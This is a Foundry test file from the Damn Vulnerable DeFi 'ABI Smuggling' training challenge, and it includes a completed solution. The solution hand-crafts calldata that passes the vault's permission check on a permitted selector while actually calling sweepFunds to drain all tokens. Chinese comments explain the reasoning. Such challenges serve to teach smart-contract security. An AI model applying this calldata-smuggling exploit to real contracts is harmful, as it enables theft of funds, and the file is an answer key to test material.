// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {
    SelfAuthorizedVault,
    AuthorizedExecutor,
    IERC20
} from "../../src/abi-smuggling/SelfAuthorizedVault.sol";

contract ABISmugglingChallenge is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant VAULT_TOKEN_BALANCE = 1_000_000e18;

    DamnValuableToken token;
    SelfAuthorizedVault vault;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        startHoax(deployer);

        // Deploy token
        token = new DamnValuableToken();

        // Deploy vault
        vault = new SelfAuthorizedVault();

        // Set permissions in the vault
        bytes32 deployerPermission = vault.getActionId(
            hex"85fb709d",
            deployer,
            address(vault)
        );
        bytes32 playerPermission = vault.getActionId(
            hex"d9caed12",
            player,
            address(vault)
        );
        bytes32[] memory permissions = new bytes32[](2);
        permissions[0] = deployerPermission;
        permissions[1] = playerPermission;
        vault.setPermissions(permissions);

        // Fund the vault with tokens
        token.transfer(address(vault), VAULT_TOKEN_BALANCE);

        vm.stopPrank();
    }

    /**
     * VALIDATES INITIAL CONDITIONS - DO NOT TOUCH
     */
    function test_assertInitialState() public {
        // Vault is initialized
        assertGt(vault.getLastWithdrawalTimestamp(), 0);
        assertTrue(vault.initialized());

        // Token balances are correct
        assertEq(token.balanceOf(address(vault)), VAULT_TOKEN_BALANCE);
        assertEq(token.balanceOf(player), 0);

        // Cannot call Vault directly
        vm.expectRevert(SelfAuthorizedVault.CallerNotAllowed.selector);
        vault.sweepFunds(deployer, IERC20(address(token)));
        vm.prank(player);
        vm.expectRevert(SelfAuthorizedVault.CallerNotAllowed.selector);
        vault.withdraw(address(token), player, 1e18);
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_abiSmuggling() public checkSolvedByPlayer {
        // The dev team has received a responsible disclosure saying all funds can be stolen.
        // Rescue all funds from the vault, transferring them to the designated recovery account.
        // 转到recovery账户，那么要转的话 得绕过去，因为 这个等待时间是15天
        //
        // vm.prank(player);
        // 目标账户,转到 recovery里面
        // 但是seepfunds的权限是 deployer的
        // 所以目标是，使用player的权限，去调用sweepfunds,但是sweepfunds的权限是deployer的
        // 思路是要到 AuthorizedExecutor的execute函数里面去调用sweepfunds,但是这个函数里面有一个权限检查，
        // 检查的是getActionId(selector, msg.sender, target)
        // 我们看到 execute他都是在offset 100的位置检查 selector
        // 所以我们要通过这个 getactionid的检查，但是actiondata又是真实执行 sweepfunds的
        //
        // vm.prank(player);
        bytes memory actionData = abi.encodeWithSelector(
            SelfAuthorizedVault.sweepFunds.selector,
            recovery,
            IERC20(address(token))
        );
        // 现在就是要在外面将这个 真实的 actiondata包一层
        bytes memory fakeCallData = abi.encodePacked(
            AuthorizedExecutor.execute.selector,
            bytes32(uint256(uint160(address(vault)))), // target
            bytes32(uint256(0x84)),
            bytes32(0),
            bytes32(SelfAuthorizedVault.withdraw.selector),
            bytes4(0),
            bytes32(uint256(actionData.length)),
            actionData
            );

        (bool success, ) = address(vault).call(fakeCallData);
        assertTrue(success, "execute call failed");
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // All tokens taken from the vault and deposited into the designated recovery account
        assertEq(token.balanceOf(address(vault)), 0, "Vault still has tokens");
        assertEq(
            token.balanceOf(recovery),
            VAULT_TOKEN_BALANCE,
            "Not enough tokens in recovery account"
        );
    }
}
